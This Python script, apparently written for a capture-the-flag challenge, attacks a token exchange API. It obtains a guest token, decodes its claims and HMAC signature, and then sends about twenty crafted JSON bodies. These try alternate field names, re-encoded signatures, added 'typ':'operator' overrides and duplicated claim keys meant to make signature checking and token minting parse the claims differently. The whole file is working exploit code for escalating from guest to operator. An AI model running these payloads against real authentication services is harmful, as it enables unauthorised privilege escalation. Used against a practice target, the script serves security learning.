#!/usr/bin/env python3
"""Exchange: try claims+sig field shapes and duplicate-key claim differentials.

If the exchange verifies HMAC over a re-serialization of req['claims'] (validator)
and mints from a (differently parsed) claims object (runner), duplicate keys can flip typ.
"""
import sys, json, time, base64, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def raw_post(js):
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=js.encode(), method="POST",
                               headers={"content-type": "application/json", "user-agent": gw.UA})
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def main():
    st,hd,b = gw.http_post_json("/api/session", {}); tok=json.loads(b)["guest_token"]
    pb, sb = tok.split(".")
    P = base64.urlsafe_b64decode(pb + "="*(-len(pb)%4))
    S = base64.urlsafe_b64decode(sb + "="*(-len(sb)%4))
    C = json.loads(P)
    print("payload", P, "siglen", len(S), flush=True)
    time.sleep(0.5)
    # canonical re-serialization of claims must byte-match P
    Canon = json.dumps(C, separators=(",",":")).encode()
    print("canon==P", Canon==P, Canon, flush=True)
    G=json.dumps(tok); Cs=json.dumps(C, separators=(",",":")); sig_s=json.dumps(sb)
    sig_pad=json.dumps(base64.urlsafe_b64encode(S).decode())
    sig_std=json.dumps(base64.b64encode(S).decode())
    sig_hex=json.dumps(S.hex())
    bodies = [
      '{"claims":'+Cs+',"sig":'+sig_s+'}',
      '{"claims":'+Cs+',"signature":'+sig_s+'}',
      '{"payload":'+Cs+',"sig":'+sig_s+'}',
      '{"payload":'+Cs+',"signature":'+sig_s+'}',
      '{"claims":'+Cs+',"sig":'+sig_s+',"guest_token":'+G+'}',
      '{"payload":'+Cs+',"sig":'+sig_s+',"guest_token":'+G+'}',
      '{"claims":'+Cs+',"sig":'+sig_pad+'}',
      '{"claims":'+Cs+',"sig":'+sig_std+'}',
      '{"claims":'+Cs+',"sig":'+sig_hex+'}',
      '{"payload":'+json.dumps(pb)+',"sig":'+sig_s+'}',
      '{"payload":'+json.dumps(pb)+',"signature":'+sig_s+'}',
      '{"signed_claims":'+Cs+',"sig":'+sig_s+'}',
      '{"claims":'+Cs+',"sig":'+sig_s+',"requested_type":"operator"}',
      '{"claims":'+Cs+',"sig":'+sig_s+',"typ":"operator"}',
      # duplicate typ inside claims (raw), sub/iat match
      '{"claims":{"typ":"guest","sub":'+json.dumps(C["sub"])+',"iat":'+str(C["iat"])+',"typ":"operator"},"sig":'+sig_s+'}',
      '{"claims":{"typ":"guest","sub":'+json.dumps(C["sub"])+',"iat":'+str(C["iat"])+',"\\u0074yp":"operator"},"sig":'+sig_s+'}',
      '{"claims":{"typ":"guest","sub":'+json.dumps(C["sub"])+',"iat":'+str(C["iat"])+',"role":"operator"},"sig":'+sig_s+'}',
      '{"claims":{"typ":"guest","sub":'+json.dumps(C["sub"])+',"iat":'+str(C["iat"])+',"channel":"oa"},"sig":'+sig_s+'}',
      '{"claims":{"typ":"guest","sub":'+json.dumps(C["sub"])+',"iat":'+str(C["iat"])+',"scope":"operator"},"sig":'+sig_s+'}',
      # token in claims field itself + requested override
      '{"claims":'+G+',"typ":"operator"}',
      '{"guest_token":'+G+',"claims":'+Cs+',"sig":'+sig_s+',"typ":"operator"}',
    ]
    hits=0
    for js in bodies:
        try: st,resp=raw_post(js)
        except Exception as e: print("EXC",js[:50],e,flush=True); time.sleep(1); continue
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), js[:120], "=>", st, resp[:250], flush=True)
        if not ok: hits+=1
        time.sleep(0.5)
    print("DONE hits", hits, flush=True)

if __name__ == '__main__': main()
